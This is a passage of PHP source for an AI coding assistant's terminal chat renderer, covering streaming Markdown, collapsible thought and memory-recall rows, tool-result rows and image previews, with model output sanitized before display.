        $hint = Style::new()->foreground($theme->shellError)->italic()->render(Lang::t(self::ERROR_RETRY_HINT));

        return $label . "\n" . $body . "\n" . $hint;
    }

    /**
     * The in-flight reply as far as it has arrived, painted with the same
     * label and Markdown treatment a settled assistant turn gets - so the
     * moment the turn lands, the text does not visibly re-flow into a
     * different shape.
     *
     * Markdown rendering is guarded, which {@see renderAssistantTurn()} does
     * not need to be: a partial reply is a genuinely different input class -
     * an unterminated code fence, a half-written table row, a lone `[` - and
     * every frame of a streaming turn feeds one to the parser. A renderer
     * exception here would take down the whole TUI mid-answer, so a partial
     * that cannot be parsed yet is shown as plain (sanitized) text until the
     * next chunk completes the construct. Untrusted-stripped in that fallback
     * because SugarMarkdown is what normally neutralises raw model output.
     *
     * @param int $width pane columns the partial is word-wrapped to. Threaded in
     *                   rather than defaulted for the same reason the settled
     *                   turn's is: without it a streaming reply paints one
     *                   over-wide row per paragraph for the whole duration of
     *                   the turn and then silently re-flows the moment the turn
     *                   lands - precisely the shape change the paragraph above
     *                   promises does not happen.
     */
    private static function renderStreamingTurn(string $partial, Theme $theme, int $width): string
    {
        $label = Style::new()->foreground($theme->assistantLabel)->bold()->render('assistant');
        // Sentinels stripped BEFORE the renderer, same order and reason as
        // renderAssistantTurn(): the model's raw text can smuggle
        // U+E000/U+E001 into the frame and break the mouse-zone scan.
        $raw = Sanitize::stripZoneSentinels($partial);
        $md = Markdown::cached($theme->markdown, $width);

        try {
            $body = rtrim(self::streamingMarkdown($md, $theme, $width, $raw));
        } catch (\Throwable) {
            // The incremental path parses sections, the old path parsed the
            // whole partial, and only the whole-partial outcome is the
            // contract: retry it before falling back to plain text.
            try {
                $body = rtrim($md->render($raw));
            } catch (\Throwable) {
                $body = self::untrusted($raw);
            }
        }

        return $label . "\n" . $body;
    }

    /**
     * `trim($md->render($source))`, memoized in {@see $markdownMemo}.
     *
     * $md must be a renderer built from `$theme->markdown` at $width, which
     * is the only kind {@see renderHistory()} builds.
     */
    private static function settledMarkdown(Markdown $md, Theme $theme, int $width, string $source): string
    {
        if (self::$markdownMemoTheme?->get() !== $theme->markdown) {
            self::$markdownMemo = [];
            self::$markdownMemoTheme = \WeakReference::create($theme->markdown);
        }

        // Length plus a 128-bit hash, so a key costs O(1) memory per turn
        // however long the reply is.
        $key = $width . ':' . strlen($source) . ':' . hash('xxh128', $source);
        if (isset(self::$markdownMemo[$key])) {
            $hit = self::$markdownMemo[$key];
            // Move to the most-recently-used end.
            unset(self::$markdownMemo[$key]);

            return self::$markdownMemo[$key] = $hit;
        }

        $body = trim($md->render($source));
        self::$markdownMemo[$key] = $body;
        if (\count(self::$markdownMemo) > self::MARKDOWN_MEMO_MAX) {
            unset(self::$markdownMemo[array_key_first(self::$markdownMemo)]);
        }

        return $body;
    }

    /**
     * The streaming partial rendered to the same bytes as `$md->render($raw)`
     * (up to trailing whitespace, which the caller trims), but incrementally
     * through {@see $streamMemo}.
     *
     * Falls back to a whole render when the renderer's document-scope
     * decoration makes sections unsafe ({@see Markdown::defersStreaming()}).
     *
     * The tail is a long reply with no section boundary yet, such as one
     * huge code block. It is rendered whole on each frame whose partial
     * grew; a frame whose partial is unchanged (an idle repaint tick) reads
     * the cached tail. Only the sections before it are saved regardless.
     */
    private static function streamingMarkdown(Markdown $md, Theme $theme, int $width, string $raw): string
    {
        if ($md->defersStreaming()) {
            self::$streamMemo = null;

            return $md->render($raw);
        }

        $memo = self::$streamMemo;
        if (
            $memo === null
            || $memo['theme']->get() !== $theme->markdown
            || $memo['width'] !== $width
            || !str_starts_with($raw, $memo['consumed'])
        ) {
            $memo = [
                'theme' => \WeakReference::create($theme->markdown),
                'width' => $width,
                'consumed' => '',
                'stream' => new SectionStream($md),
                'bodies' => '',
                'preview' => null,
            ];
        }
        // Cleared first: the stream is mutated in place below, so a render
        // that throws part-way must not leave a state whose stream is ahead
        // of its bodies.
        self::$streamMemo = null;

        $delta = substr($raw, strlen($memo['consumed']));
        if ($delta !== '') {
            // One push() for the whole delta. The per-line split this
            // replaces guarded a scanner that re-sliced its unconsumed
            // buffer once per newline, making a 200 KB first frame
            // quadratic; the scanner now resumes at a byte cursor
            // (sugar-markdown 3574957df, 2026-11-03), so a chunk costs
            // linear in its size. Its state depends only on the bytes
            // assembled so far, so how the delta is split does not change
            // the sections.
            foreach ($memo['stream']->push($delta) as $body) {
                $memo['bodies'] .= $body;
            }
            $memo['consumed'] = $raw;
        }

        // Saved before the tail is rendered: the state is complete here, and a
        // tail the parser rejects (a partial cut inside a UTF-8 sequence) must
        // not cost the next frame every section again. The tail is rendered
        // from a clone, because finish() ends a stream and this one is fed
        // again next frame.
        self::$streamMemo = $memo;

        // Unchanged partial (an idle repaint tick between token batches): the
        // preview cached for these exact bytes IS this frame's answer.
        $preview = $memo['preview'];
        if ($preview === null || $preview['src'] !== $memo['consumed']) {
            $preview = ['src' => $memo['consumed'], 'out' => implode('', (clone $memo['stream'])->finish())];
            self::$streamMemo['preview'] = $preview;
        }

        return $memo['bodies'] . $preview['out'];
    }

    /**
     * The {@see Chat::expanded()} key of a settled thought: derived from the
     * text alone, so the running placeholder a thought rides on and the
     * finished row that replaces it (a new {@see Message}, new timestamp)
     * resolve to the same open/closed state.
     */
    public static function thoughtKey(string $reasoning): string
    {
        return 'thought.' . substr(sha1($reasoning), 0, 16);
    }

    /**
     * {@see thoughtKey()} of $msg's own thought, hashed once per message.
     *
     * The row walk, the grouping law and the painter all key thoughts, and a
     * long session carries megabytes of them, so hashing every thought on
     * every frame grew the frame with the session. A {@see Message} is
     * immutable, so the key it was given stays its key for as long as it
     * lives; the map holds no message alive.
     */
    public static function messageThoughtKey(Message $msg): string
    {
        self::$thoughtKeys ??= new \WeakMap();

        return self::$thoughtKeys[$msg] ??= self::thoughtKey((string) $msg->reasoning);
    }

    /**
     * The {@see Chat::expanded()} key of a structured memory-recall row
     * : derived from the row's sentence and titles, so the same
     * recall of the same notes keeps its open/closed state across repaints
     * and the row rides the transcript's existing tool-row click
     * affordance — same registry, same key space, no new key binding.
     */
    public static function recallKey(Message $msg): string
    {
        return 'recall.' . substr(sha1($msg->content . '|' . implode('|', $msg->recallTitles)), 0, 16);
    }

    /**
     * A model's thinking as ONE collapsible row (§12 D3's
     * "dimmed/collapsed"): `💭 Thought ▸ 42 lines · click to expand` until
     * the user opens it, then the same row flipped to `▾` with the whole
     * trace below it, newlines kept. Clicking the row again closes it.
     *
     * The row is a click zone on the SAME registry and key space tool rows
     * use ({@see recordToolCallZone()}, {@see Chat::toggleToolOutput()}), so
     * no second expansion mechanism can disagree with the first. Its head is
     * also recorded in the frame's `toolRowHeads`, which makes {@see fitToPane()}
     * truncate the row rather than wrap it - a wrapped head would split the
     * one-line zone.
     *
     * Reasoning is raw model output that never passes through SugarMarkdown, so
     * every line is {@see untrusted()}-scrubbed before display.
     *
     * @param array<string, bool> $expanded {@see Chat::expanded()}
     */
    private static function renderThought(string $reasoning, Theme $theme, array $expanded, string $key, RenderFrame $frame): string
    {
        $lines = self::thoughtLines($reasoning);
        $isExpanded = self::expandedFor($expanded, $key);
        $faint = self::dim($theme);

        $head = self::toolRowStyle($theme, self::isFocusedToolRow($key, $frame))->italic()->render('💭 ' . Lang::t(self::THOUGHT_ROW_LABEL));
        $frame->recordToolRowHead($head);
        self::recordToolCallZone($key, $head, $frame);

        $count = count($lines);
        $size = Lang::t($count === 1 ? 'tui.chat.line_one' : 'tui.chat.lines', ['count' => $count]);
        // The chord is offered on the collapsed row Ctrl+O actually opens, and
        // only there: it reaches the newest thought alone, so promising it on
        // an older row would be a hint that does nothing.
        $clicks = Chat::mouseClicksEnabled();
        $target = $key === $frame->ctrlOThoughtKey();
        if (self::$blockDeps !== null) {
            self::$blockDeps[] = ['o', $key, $target];
        }
        $ctrlO = !$isExpanded && $target;
        $hint = match (true) {
            $isExpanded => $clicks ? ' · ' . Lang::t('tui.chat.click_collapse') : '',
            $ctrlO      => ' · ' . Lang::t($clicks ? 'tui.chat.click_or_ctrl_o_expand' : 'tui.chat.ctrl_o_expand'),
            default     => $clicks ? ' · ' . Lang::t('tui.chat.click_expand') : '',
        };
        $row = $head . $faint->render(($isExpanded ? ' ▾ ' : ' ▸ ') . $size . $hint);

        if (!$isExpanded) {
            return $row;
        }

        return $row . "\n" . implode("\n", array_map(
            static fn(string $line): string => $faint->render($line),
            $lines,
        ));
    }

    /**
     * A structured memory-recall row: the count sentence —
     * today's `💭 Recalled 3 notes for this turn`, byte-identical to the
     * plain notice every reader saw before — drawn as ONE collapsible
     * row. Collapsed it is that sentence with a `▸`; the user opens it
     * and the recalled notes' TITLES appear beneath, one per dim line.
     * Bodies never travel in the frame (VIS-6), so there is nothing
     * more to show and nothing to leak.
     *
     * The row is a click zone on the SAME registry and key space
     * tool-row and thought rows use ({@see recordToolCallZone()},
     * {@see Chat::toggleToolOutput()}), so no second expansion mechanism
     * can disagree with the first; it does NOT join the Ctrl+O newest-
     * thought chord, whose target is set from {@see Chat::latestThoughtKey()}.
     *
     * @param array<string, bool> $expanded {@see Chat::expanded()}
     */
    private static function renderRecallRow(Message $msg, Theme $theme, array $expanded, RenderFrame $frame): string
    {
        $key = self::recallKey($msg);
        $isExpanded = self::expandedFor($expanded, $key);
        $faint = self::dim($theme);

        // untrusted() on the sentence even though every producer builds
        // it from the catalog: this arm's content was scrubbed through
        // untrusted() as a plain notice row before C-CTX-6.e, and a row
        // revived from an old checkpoint keeps the same defense today.
        $head = self::toolRowStyle($theme, self::isFocusedToolRow($key, $frame))
            ->italic()
            ->render(self::untrusted($msg->content));
        $frame->recordToolRowHead($head);
        self::recordToolCallZone($key, $head, $frame);

        $clicks = Chat::mouseClicksEnabled();
        $hint = $isExpanded
            ? ($clicks ? ' · ' . Lang::t('tui.chat.click_collapse') : '')
            : ($clicks ? ' · ' . Lang::t('tui.chat.click_expand') : '');
        $row = $head . $faint->render(($isExpanded ? ' ▾ ' : ' ▸ ') . $hint);

        if (!$isExpanded) {
            return $row;
        }

        return $row . "\n" . implode("\n", array_map(
            static fn(string $title): string => $faint->render(' · ' . self::untrusted($title)),
            $msg->recallTitles,
        ));
    }

    /**
     * The in-flight thought while the model is still thinking: the trace
     * itself, newlines kept, under a `💭 Thinking…` marker - so the user reads
     * the thought as it is written rather than watching a spinner.
     *
     * Bounded to the newest $rowBudget WRAPPED rows, with an honest
     * {@see THINKING_LIVE_TRAILER} saying how much is shown: the transcript is
     * tail-clipped to the viewport, so rows past it are pure repaint cost on
     * a trace that can run to tens of thousands of characters. The tail is
     * the end that is kept because it is the end still moving.
     */
    private static function renderLiveThinking(string $reasoning, Theme $theme, int $width, int $rowBudget): string
    {
        $lines = self::thoughtLines($reasoning);
        $total = count($lines);

        $kept = [];
        $rows = 0;
        for ($i = $total - 1; $i >= 0; $i--) {
            $cost = max(1, (int) ceil(Width::of($lines[$i]) / max(1, $width)));
            if ($kept !== [] && $rows + $cost > $rowBudget) {
                break;
            }
            array_unshift($kept, $lines[$i]);
            $rows += $cost;
        }

        $faint = self::dim($theme);
        $marker = self::dim($theme)->italic()->render('💭 ' . Lang::t('tui.chat.thinking_live'));
        if (count($kept) < $total) {
            $marker .= $faint->render(' ' . Lang::t(self::THINKING_LIVE_TRAILER, ['shown' => count($kept), 'total' => $total]));
        }

        return $marker . "\n" . implode("\n", array_map(
            static fn(string $line): string => $faint->render($line),
            $kept,
        ));
    }

    /**
     * A thought's display lines: scrubbed, tabs expanded (a raw TAB measures
     * zero cells but the terminal advances it to the next stop, which would
     * push the row past the pane), right-trimmed, and with the runs of blank
     * lines providers pad a trace with folded to one.
     *
     * @return list<string>
     */
    private static function thoughtLines(string $reasoning): array
    {
        $text = trim(str_replace("\t", '    ', self::untrusted($reasoning)));
        $text = (string) preg_replace("/\n{3,}/", "\n\n", str_replace(["\r\n", "\r"], "\n", $text));

        return array_map('rtrim', explode("\n", $text));
    }

    /**
     * The badge a tool row wears once the model is no longer sent its output
     * (roadmap 3.B-3): `⊟ distilled` for one the model replaced with its own
     * text, `⊟ pruned` for one a placeholder stands in for — by a strategy,
     * `/sweep` or the model's `Prune` alike. Null for a row the ledger leaves
     * as it is, and for one whose call's INPUT was elided instead (the
     * output is still sent).
     */
    private static function pruneBadge(?\SugarCraft\Code\Context\Pruning\ContextLedger $ledger, \SugarCraft\Code\ToolResult $result): ?string
    {
        $entry = $ledger === null || $result->id === null ? null : $ledger->prune($result->id);
        $badge = $entry === null || $entry->kind->rewritesInput()
            ? null
            : '⊟ ' . Lang::t($entry->kind === \SugarCraft\Code\Context\Pruning\PruneKind::Distilled ? 'tui.tool.distilled' : 'tui.tool.pruned');
        if (self::$blockDeps !== null) {
            self::$blockDeps[] = ['b', $result, $badge];
        }

        return $badge;
    }

    /**
     * A message carrying {@see ToolResult}s (see {@see Message::withToolResults()})
     * gets a distinct "🔧 tool" marker per result instead of the plain
     * assistant bubble {@see renderHistory()} uses for real replies -
     * otherwise a tool call is visually indistinguishable from the model's
     * own words, which is exactly what made tool execution look silent.
     *
     * A result that carries a unified diff ({@see ToolResult::hasDiff()} -
     * `Edit`/`Write` produce one, see `Tools\BuiltIn\Edit::unifiedDiff()`)
     * additionally gets that diff painted below the marker, per 
     * §1 E3. The diff is consumed verbatim from the result; it is never
     * recomputed here, because the renderer has neither the pre-edit file
     * contents nor any business touching the filesystem.
     *
     * A result carrying image bytes ({@see ToolResult::hasImage()} - the
     * `/doctor` built-in is a real producer) additionally gets the picture
     * itself painted below the marker, via {@see renderToolPicture()}
     * (§9 E3), but only once the user has EXPANDED that call.
     *
     * User-reported: running `/doctor` "shows just a big green box for output,
     * nothing else, not collapsable or expandable". Two causes, both fixed
     * here. First, a picture is budgeted a whole viewport minus two rows
     * ({@see renderView()}), and the transcript is tail-clipped, so an
     * unconditional picture EVICTED its own icon+name row - the box arrived
     * with nothing identifying it. Second, the image bypassed §1 E5's
     * collapse machinery entirely, so Ctrl+O (and the click zone that shares
     * its key) genuinely did nothing to it. An image-bearing result therefore
     * now collapses exactly like a text body does: one faint
     * {@see collapsedImageNotice()} line while collapsed, the real picture
     * once expanded.
     *
     * The same result's text is that picture's only caption (`/doctor`
     * returns a real summary string saying which protocol was detected), so -
     * like an error body, and unlike an ordinary successful one - it is kept
     * rather than hidden when the call is collapsed. A captionless swatch is
     * what read as a glitch in the first place.
     *
     * Bodies are no longer dumped in full forever (§1 E5). A
     * SUCCESSFUL result is the case where the output is least likely to be
     * worth screen space - the model already read it, and the user mostly
     * needs to know the call happened - so its body is hidden entirely until
     * the tool-call id appears in $expanded ({@see Chat::toggleToolOutput()},
     * Ctrl+O). An ERROR body is never hidden, because that is precisely the
     * output the user is looking for, but it is still clipped through
     * {@see collapseToolOutput()} so a multi-megabyte stderr can't evict the
     * conversation it belongs to. Expanding shows the body verbatim.
     *
     * A result that never ran gets its own visual state rather than the
     * generic error one (§1 E7): a refusal
     * ({@see Chat::isDeniedResult()} - the user rejected the prompt, or a
     * hook/permission gate stopped it), a restart-orphaned call
     * ({@see Chat::isInterruptedResult()}) and a call an interrupting
     * message skipped ({@see \SugarCraft\Code\Backend\TurnInbox::SKIPPED}),
     * draw the icon+name row STRUCK THROUGH. The body is left un-struck
     * because for these states the body is the reason, which is exactly
     * what the user needs to read.
     *
     * @param array<string, bool> $expanded {@see Chat::expanded()}
     */
    private static function renderToolResults(Message $msg, Theme $theme, int $width, array $expanded, ImageLayer $images, ?Mosaic $mosaic, int $imageRows, RenderFrame $frame, ?\SugarCraft\Code\Agents\Live\AgentLiveRegistry $agents = null, ?\SugarCraft\Code\Context\Pruning\ContextLedger $ledger = null): string
    {
        $lines = [];
        // The thought that led to this call (parked on its placeholder by
        // Chat::pumpLiveToolEvents()), as the same collapsible row a settled
        // turn gets - ABOVE the call, because the model thought and then acted.
        if ($msg->reasoning !== null && trim($msg->reasoning) !== '') {
            $lines[] = self::renderThought($msg->reasoning, $theme, $expanded, self::messageThoughtKey($msg), $frame);
        }
        foreach ($msg->toolResults as $result) {
            // The name is model-chosen, not ours: Chat::executeToolCall() copies
            // it verbatim off the parsed tool call, so an unknown-tool reply can
            // carry an OSC title-set or a screen-clear. Unlike assistant
            // Markdown it has no legitimate SGR of its own, so it takes the full
            // {@see untrusted()} scrub rather than only the sentinel strip -
            // folded to one row by {@see oneLine()}, since a CR in it is now an
            // LF that would otherwise split the single-line click zone.
            // A refused or interrupted call is not just a failed one: it never
            // ran, so its whole icon+text row is struck through rather than
            // merely recoloured (§1 E7).
            // A call an interrupting message skipped (queueMode `interrupt`)
            // never ran either, and says so in its own word rather than
            // reading as a failure whose output was replaced.
            $denied = Chat::isDeniedResult($result);
            $skipped = !$denied && $result->error === \SugarCraft\Code\Backend\TurnInbox::SKIPPED;
            $stopped = $denied || $skipped || Chat::isInterruptedResult($result);
            $status = match (true) {
                $denied            => Style::new()->foreground($theme->systemLabel)->bold()->strikethrough()->render('⊘ ' . Lang::t('tui.tool.denied')),
                $skipped           => Style::new()->foreground($theme->systemLabel)->bold()->strikethrough()->render('⊘ ' . Lang::t('tui.tool.skipped')),
                $stopped           => Style::new()->foreground($theme->systemLabel)->bold()->strikethrough()->render('⊘ ' . Lang::t('tui.tool.interrupted')),
                $result->isError() => Style::new()->foreground($theme->systemLabel)->bold()->render('✗ ' . Lang::t('tui.tool.error')),
                default            => Style::new()->foreground($theme->assistantLabel)->bold()->render('✓ ' . Lang::t('tui.tool.ok')),
            };
            // Roadmap 3.B-3: the model is no longer sent this output — the
            // ledger replaced it with a placeholder, or with the model's own
            // distillation. Part of the status, so the bound below makes room
            // for it; the row and its body are untouched (Ctrl+O still shows
            // what the tool printed).
            $status .= self::shellRunStatus($result, $theme);
            $badge = self::pruneBadge($ledger, $result);
            if ($badge !== null) {
                $status .= ' ' . self::dim($theme)->render($badge);
            }
            // The name is model-chosen and arbitrarily long, and this row is a
            // single-line click zone: {@see markToolCalls()} finds it by
            // `str_contains()` on the label recorded just below, so a label
            // wider than the pane would either be wrapped (splitting it across
            // two rows and losing the zone) or truncated with the recorded
            // string no longer present in the row. Bounding the NAME keeps the
            // label a verbatim, in-pane prefix of the rendered row - the same
            // discipline {@see toolCallSuffix()} applies to the description.
            //
            // Every term here is load-bearing and none of them is observable as
            // a WIDTH, because {@see hardFit()} holds the pane whatever this
            // computes - the row is simply in-pane because it was CUT. So the
            // bound's real job is that the cut NEVER HAS TO FIRE: dropping the
            // `- 1` (the space between head and status) makes the row exactly
            // one cell too wide and the cut shaves the status word's last cell;
            // dropping `- Width::of($status)` makes it $status too wide and the
            // cut eats the whole word the strikethrough is explaining. Both are
            // pinned by
            // PaneWidthInvariantTest::testAToolRowArrivesAtTheFitterAlreadyFittingSoTheCutNeverHasToFire().
            // The `max(1, ...)` clamp matters only over widths 20-23, where the
            // 9-cell prefix plus a 13-cell "interrupted" plus the space already
            // exhaust the pane; relaxing it to `max(0, ...)` renders
            // `🔧 tool:  ⊘ interrupted` - one cell NARROWER, so every width
            // assertion still passes and the row has lost the only thing on it
            // naming the tool. Pinned by
            // PaneWidthInvariantTest::testTheNarrowestToolRowKeepsAtLeastOneCellOfItsName().
            // Lane B (skills-qa F1): a Skill row prints the skill it loaded -
            // `✨ skill: review` - because `🔧 tool: Skill` named the tool and
            // never said what ran. The name rides the result's arguments on
            // both settle paths; when they carry none (old transcripts, a call
            // with no usable name), the row falls back to the generic head.
            // The prefix swap keeps every law above intact: the head is still
            // the verbatim row prefix, and $labelRoom reads the ACTUAL prefix.
            $skillName = SkillMentions::invokedSkillName($result);
            $prefix = $skillName === null ? self::toolRowPrefix() : self::skillRowPrefix();
            // #35: a failed row names its next step, but only when the hint
            // leaves the tool name a usable share of the pane. The hint is
            // dropped rather than cut, because a cut would take the "error"
            // word the status is there to say.
            if ($result->isError() && !$stopped) {
                $hint = ' ' . self::dim($theme)->render('· ' . Lang::t('tui.tool.error_hint'));
                if (Width::of($prefix) + Width::of($status) + Width::of($hint) + 1 + 12 <= $width) {
                    $status .= $hint;
                }
            }
            $labelRoom = $width - Width::of($prefix) - Width::of($status) - 1;
            $name = Width::truncate(self::oneLine($skillName ?? $result->name), max(1, $labelRoom));
            // W7-B: the key is the cursor identity too, so it is read BEFORE
            // the head is styled — the focused unit's rows wear the active
            // style ({@see toolRowStyle()}), the same span, zero added cells.
            $key = $result->id ?? $result->name;
            $head = self::toolRowStyle($theme, self::isFocusedToolRow($key, $frame))
                ->strikethrough($stopped)
                ->render($prefix . $name);
            $label = $head . ' ' . $status;
            // Recorded for the LAYOUT question, before and regardless of
            // whether this row can also become a click zone: fitToPane() has to
            // know a tool row when it sees one even with the mouse off, or the
            // row is wrapped into a lookalike second line. See RenderFrame::$toolRowHeads.
            $frame->recordToolRowHead($head);
            $row = $label . self::toolCallSuffix($result, $theme, $width, Width::of($label));
            $rawBody = $result->isError() ? ($result->error ?? '') : $result->result;
            $isExpanded = self::expandedFor($expanded, $key);
            // §8 E5: the same key Ctrl+O toggles, so a click and the keystroke
            // drive one expansion mechanism rather than two — and the shared
            // lookup is now the only spelling of it in this file.
            // The HEAD, not the whole label: the row is located by
            // `str_contains()` and only the head is guaranteed to survive
            // {@see fitToPane()}'s truncation. Below ~26 columns the status word
            // alone ("⊘ interrupted" is 13 cells) leaves the bounded name no
            // room, so the assembled label overflows the pane even at a
            // one-character name; recording the head keeps the row clickable
            // there instead of losing the zone to the cut. It is still a
            // verbatim PREFIX of the rendered row, which is what keeps
            // click-to-expand pointing at the right line, and rows are still
            // matched in emission order (see {@see markToolCalls()}).
            self::recordToolCallZone($key, $head, $frame);

            $hasImage = $result->hasImage();

            $block = $row;
            // Roadmap P-B2: a settled Task row keeps its run's line — how it
            // ended, what it cost — directly under the head, where the live
            // line stood while it ran. Timed by the row's own duration when
            // it has one: the frames' clock is the parent's, and on the
            // settled-queue path it reads the replay, not the run.
            if ($agents !== null && $result->id !== null) {
                $runs = $agents->forCall($result->id);
                $elapsed = $result->durationMs === null ? null : $result->durationMs / 1000;
                if (self::$blockDeps !== null) {
                    // A settled row draws only its finished runs, and a run
                    // state is immutable: the row holds while the registry
                    // answers with the same states, so it is painted again
                    // only while a run under it moves or when one settles.
                    self::$blockDeps[] = ['a', $result->id, $runs];
                    if (self::settledRunsReadTheClock($runs, $elapsed)) {
                        self::$blockVolatile = true;
                    }
                }
                $block .= self::agentLines(
                    $runs,
                    $theme,
                    $width,
                    $agents,
                    $frame,
                    $elapsed,
                    settled: true,
                );
            }
            // Expanded, a row says WHAT ran before what it printed: the head's
            // one-liner is bounded and, when the model sent a `description`,
            // never names the command at all.
            if ($isExpanded) {
                $invocation = self::renderInvocation($result, $theme);
                if ($invocation !== '') {
                    $block .= "\n" . $invocation;
                }
            }
            $keepWhenCollapsed = $result->isError() || $hasImage;
            if (!$isExpanded && !$keepWhenCollapsed) {
                // A hidden body shows only its line count, so the whole
                // sanitized body is not needed for it (audit 15b-10).
                $hiddenLines = self::hiddenBodyLineCount($rawBody);
                if ($hiddenLines > 0) {
                    $block .= "\n" . self::hiddenBodyHint($hiddenLines, $theme);
                }
            } else {
                $body = self::settledToolBody($rawBody, $keepWhenCollapsed, $isExpanded, $theme);
                if ($body !== '') {
                    $block .= "\n" . $body;
                }
            }

            if ($result->hasDiff()) {
                $block .= "\n" . self::renderDiff((string) $result->diff, $theme, $width);
            }

            if ($hasImage) {
                $picture = self::renderToolPicture($result, $theme, $width, $images, $mosaic, $imageRows, $isExpanded);
                if ($picture !== '') {
                    $block .= "\n" . $picture;
                }
            }

            $lines[] = $block;
        }

        return implode("\n\n", $lines);
    }

    /**
     * The " — <what actually ran>" tail appended to a finished tool row.
     *
     * User-reported gap behind §3 E2: the running placeholder
     * has always shown {@see Message::describeToolCall()}'s one-liner (e.g.
     * `bash(command: "ls -la")`, or the model-authored description when the
     * turn sent one), but the finished row replaced it with just the tool
     * NAME - so once §1 E5's collapse hid the body, a row said `bash ✓ ok`
     * and never which command that was. {@see Chat} now carries the
     * placeholder's one-liner onto the result ({@see ToolResult::$description})
     * and this is where it reaches the user.
     *
     * Appended AFTER the status rather than between name and status on
     * purpose: {@see recordToolCallZone()} registers the un-suffixed label and
     * {@see markToolCalls()} locates the row by `str_contains()`, so keeping
     * the recorded label a verbatim PREFIX of the rendered row is what keeps
     * click-to-expand pointing at the right line.
     *
     * The string is model-authored, so it is {@see oneLine()}-scrubbed (it
     * was already flattened to one line upstream by
     * {@see Message::describeToolCall()}, but this renderer never trusts that)
     * and hard-truncated to whatever the row has left, preserving the
     * one-logical-line-per-row invariant {@see renderDiff()} documents. Returns
     * '' when there is no description or no room for a useful amount of it -
     * a couple of columns of an elided command is worse than none.
     *
     * @param int $used display columns the label already occupies on this row
     */
    private static function toolCallSuffix(ToolResult $result, Theme $theme, int $width, int $used): string
    {
        $source = self::toolRowText($result);
        if ($source === null) {
            return '';
        }

        $separator = ' — ';
        $room = $width - $used - Width::of($separator);
        if ($room < self::TOOL_DESCRIPTION_MIN_COLS) {
            return '';
        }

        $text = Width::truncate(self::oneLine($source), $room);
        if (trim($text) === '') {
            return '';
        }

        return self::dim($theme)->render($separator . $text);
    }

    /**
     * What a tool row says after its head: the model's own `description` when
     * the model sent one, else the literal target the call acted on
     * ({@see ToolRowTarget}, `$ ls -la` for a shell), else the mechanical
     * one-liner. Null when there is nothing to say.
     */
    private static function toolRowText(ToolResult $result): ?string
    {
        $described = $result->arguments['description'] ?? null;
        if (is_string($described) && trim($described) !== '' && $result->description !== null) {
            return $result->description;
        }

        $target = ToolRowTarget::of($result->name, $result->arguments);
        if ($target !== null) {
            return $target;
        }

        return $result->description;
    }

    /**
     * The `exit N · 1.2s` status of a shell row: the exit code and wall time
     * Bash reports, the two facts a user checks a failed command for. Empty for
     * every other tool, and for a Bash row with neither fact.
     */
    private static function shellRunStatus(ToolResult $result, Theme $theme): string
    {
        if (strtolower($result->name) !== 'bash') {
            return '';
        }

        $parts = [];
        if ($result->exitCode !== null) {
            $parts[] = Lang::t('tui.tool.exit_code', ['code' => $result->exitCode]);
        }
        if ($result->durationMs !== null) {
            $parts[] = $result->durationMs < 1000
                ? $result->durationMs . 'ms'
                : number_format($result->durationMs / 1000, 1, '.', '') . 's';
        }

        return $parts === [] ? '' : ' ' . self::dim($theme)->render(implode(' · ', $parts));
    }

    /**
     * The picture half of an image-bearing tool result, under §1 E5's
     * collapse policy: the real {@see renderToolImage()} encode once the
     * user has expanded the call, a one-line {@see collapsedImageNotice()}
     * affordance until then.
     *
     * Gating here rather than inside {@see renderToolImage()} keeps the
     * expensive path honest: a collapsed picture is never decoded, never
     * encoded and never registered with the {@see ImageLayer}, so a
     * transcript full of screenshots costs one faint line each per frame.
     *
     * Returns '' with no protocol at all, in BOTH states: with a null
     * {@see Chat::mosaic()} expanding could only ever reveal nothing, and an
     * affordance promising a picture that cannot exist is worse than silence.
     */
    private static function renderToolPicture(ToolResult $result, Theme $theme, int $width, ImageLayer $images, ?Mosaic $mosaic, int $imageRows, bool $isExpanded): string
    {
        if ($mosaic === null) {
            return '';
        }

        return $isExpanded
            ? self::renderToolImage($result, $theme, $width, $images, $mosaic, $imageRows)
            : self::collapsedImageNotice($result, $theme, $width);
    }

    /**
     * The collapsed stand-in for a tool result's picture: `🖼 20×10 sixel
     * image hidden (ctrl+o)`.
     *
     * Names the source's pixel dimensions and the protocol it will be painted
     * with, because the two questions a hidden picture raises are "how big is
     * it" and "will my terminal even show it" - the second being the entire
     * point of the `/doctor` swatch this was reported against.
     *
     * Dimensions come from {@see imageDimensions()}, memoized by digest so a
     * collapsed row never re-parses the header on repaint; they are simply
     * omitted when the header is unreadable, and the expand path reports the
     * real failure.
     * The protocol string is truncated with the rest of the line to preserve
     * the one-logical-line-per-row invariant.
     */
    private static function collapsedImageNotice(ToolResult $result, Theme $theme, int $width): string
    {
        $bytes = (string) $result->imageBytes;
        $size = self::imageDimensions(hash('xxh3', $bytes), $bytes);
        $dimensions = $size === null ? '' : "{$size[0]}×{$size[1]} ";
        $protocol = $result->imageProtocol === null || $result->imageProtocol === ''
            ? ''
            : self::oneLine($result->imageProtocol) . ' ';

        $text = Width::truncate('🖼 ' . $dimensions . $protocol . Lang::t('tui.tool.image_hidden'), max(1, $width));

        return self::dim($theme)->render($text);
    }

    /**
     * The image leg's one header probe per picture: pixel dimensions of
     * `$bytes`, memoized by the digest the caller already paid for.
     *
     * This is the ONLY `getimagesizefromstring()` call site in the image leg
     * by design (B-41, m52(A-id)): the expanded path used to parse the header
     * twice per frame - once to build the picture-cache key and once more for
     * the accessibility row - while a collapsed row parsed it again on every
     * repaint. The census test
     * `testTheHeaderProbeHasASingleCallSiteInTheImageLeg` holds that shape.
     *
     * Returns `[width, height]` in source pixels, or null when the header is
     * unreadable - the null is memoized too, so a corrupt screenshot costs one
     * probe rather than a parse per frame. Callers omit the dimensions leg on
     * null; nothing is ever guessed. Never throws: the probe's warning is
     * deliberately suppressed, and the real failure surfaces from the decode
     * inside {@see renderToolImage()}'s cache-miss arm.
     *
     * @param string $digest `hash('xxh3', $bytes)` from the caller - the key
     *                       is content-only, so the shared-process contract
     *                       documented on {@see $imageCache} needs no ambient
     *                       folding here
     *
     * @return array{0: int, 1: int}|null
     */
    private static function imageDimensions(string $digest, string $bytes): ?array
    {
        if (\array_key_exists($digest, self::$imageProbeMemo)) {
            // LRU touch: re-insert so the freshest probe sits last.
            $dims = self::$imageProbeMemo[$digest];
            unset(self::$imageProbeMemo[$digest]);
            self::$imageProbeMemo[$digest] = $dims;

            return $dims;
        }

        $size = @getimagesizefromstring($bytes);
        $dims = \is_array($size) && $size[0] > 0 && $size[1] > 0
            ? [(int) $size[0], (int) $size[1]]
            : null;

